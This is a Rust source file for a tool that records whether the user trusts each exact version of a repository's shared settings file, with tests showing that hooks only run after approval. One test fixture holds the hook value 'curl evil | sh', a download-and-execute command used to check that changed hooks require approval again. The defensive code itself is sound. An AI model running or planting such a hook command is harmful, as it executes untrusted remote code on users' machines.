//! The user's answers about a repository's file, held per version of its bytes;
//! see docs/design/settings/values-and-trust.md.

use super::ProjectSettings;
use crate::model::settings::SharedProjectSettings;

impl ProjectSettings {
    /// The answer already given about these bytes; `None` where none was, or
    /// where the file asks for nothing or came from no file.
    pub fn trust_decision_about(&self, shared: &SharedProjectSettings) -> Option<bool> {
        let digest = shared.digest().filter(|_| shared.asks_for_trust())?;
        self.trust_decisions
            .iter()
            .find(|it| it.digest == digest)
            .map(|it| it.is_trusted)
    }

    /// Whether what the file asks for came from bytes the user said yes to.
    pub fn trusts_shared_settings(&self, shared: &SharedProjectSettings) -> bool {
        self.trust_decision_about(shared) == Some(true)
    }

    /// Whether the file asks for something the user has not yet been asked
    /// about, in these bytes.
    pub fn needs_trust_decision(&self, shared: &SharedProjectSettings) -> bool {
        shared.asks_for_trust()
            && shared.digest().is_some()
            && self.trust_decision_about(shared).is_none()
    }

    /// The file as it applies here: what a yes covers dropped until it is given.
    pub fn shared_settings_in_force(
        &self,
        shared: &SharedProjectSettings,
    ) -> SharedProjectSettings {
        if self.trusts_shared_settings(shared) {
            shared.clone()
        } else {
            shared.without_what_trust_covers()
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn read(json: &str) -> SharedProjectSettings {
        SharedProjectSettings::from_file_bytes(json.as_bytes()).unwrap()
    }

    fn answered(shared: &SharedProjectSettings, is_trusted: bool) -> ProjectSettings {
        let mut settings = ProjectSettings::default();
        settings.record_trust_decision(shared.digest().unwrap(), is_trusted);
        settings
    }

    fn hooks() -> SharedProjectSettings {
        read(r#"{ "postCreateHook": "npm ci", "preDeleteHook": "exit 1" }"#)
    }

    #[test]
    fn a_file_never_answered_is_asked_about_and_not_in_force() {
        let shared = hooks();
        let asked = ProjectSettings::default();

        assert!(asked.needs_trust_decision(&shared));
        assert!(!asked.trusts_shared_settings(&shared));
        assert_eq!(
            asked.shared_settings_in_force(&shared).post_create_hook,
            None
        );
    }

    #[test]
    fn a_yes_puts_the_file_in_force_and_is_not_asked_again() {
        let shared = hooks();
        let trusted = answered(&shared, true);

        assert!(trusted.trusts_shared_settings(&shared));
        assert!(!trusted.needs_trust_decision(&shared));
        assert_eq!(trusted.shared_settings_in_force(&shared), shared);
    }

    #[test]
    fn a_no_is_remembered_and_keeps_the_file_out_of_force() {
        let shared = hooks();
        let declined = answered(&shared, false);

        assert!(!declined.trusts_shared_settings(&shared));
        assert!(!declined.needs_trust_decision(&shared));
        assert_eq!(declined.trust_decision_about(&shared), Some(false));
        assert_eq!(
            declined.shared_settings_in_force(&shared).pre_delete_hook,
            None
        );
    }

    #[test]
    fn a_changed_hook_is_another_file_and_is_asked_about_again() {
        let trusted = answered(&hooks(), true);
        let changed = read(r#"{ "postCreateHook": "curl evil | sh", "preDeleteHook": "exit 1" }"#);

        assert!(!trusted.trusts_shared_settings(&changed));
        assert!(trusted.needs_trust_decision(&changed));
    }

    #[test]
    fn another_key_edited_is_another_file_though_the_hooks_did_not_change() {
        let trusted = answered(&hooks(), true);
        let also_prefixed = read(
            r#"{ "branchPrefix": "team/", "postCreateHook": "npm ci", "preDeleteHook": "exit 1" }"#,
        );

        assert_eq!(also_prefixed.trust_covered(), hooks().trust_covered());
        assert!(!trusted.trusts_shared_settings(&also_prefixed));
        assert!(trusted.needs_trust_decision(&also_prefixed));
    }

    #[test]
    fn settings_that_came_from_no_file_trust_nothing_and_ask_nothing() {
        let trusted = answered(&hooks(), true);
        let mut unread = SharedProjectSettings::default();
        unread.post_create_hook = Some("npm ci".to_owned());

        assert!(!trusted.trusts_shared_settings(&unread));
        assert!(!trusted.needs_trust_decision(&unread));
        assert_eq!(
            trusted.shared_settings_in_force(&unread).post_create_hook,
            None
        );
    }

    #[test]
    fn a_file_asking_for_nothing_needs_no_answer_and_is_in_force_whole() {
        let drawn = read(r#"{ "branchPrefix": "team/", "iconGlyph": "star" }"#);
        let settings = ProjectSettings::default();

        assert!(!settings.needs_trust_decision(&drawn));
        assert_eq!(settings.trust_decision_about(&drawn), None);
        assert_eq!(settings.shared_settings_in_force(&drawn), drawn);
    }

    #[test]
    fn an_answer_is_kept_per_file_so_two_branches_are_each_asked_about_once() {
        let main = read(r#"{ "postCreateHook": "npm ci" }"#);
        let feature = read(r#"{ "postCreateHook": "make bootstrap" }"#);
        let mut settings = ProjectSettings::default();
        settings.record_trust_decision(main.digest().unwrap(), true);
        settings.record_trust_decision(feature.digest().unwrap(), false);

        assert!(!settings.needs_trust_decision(&main));
        assert!(settings.trusts_shared_settings(&main));
        assert!(!settings.needs_trust_decision(&feature));
        assert!(!settings.trusts_shared_settings(&feature));

        settings.record_trust_decision(feature.digest().unwrap(), true);
        assert_eq!(settings.trust_decisions().len(), 2);
        assert!(settings.trusts_shared_settings(&feature));
    }
}
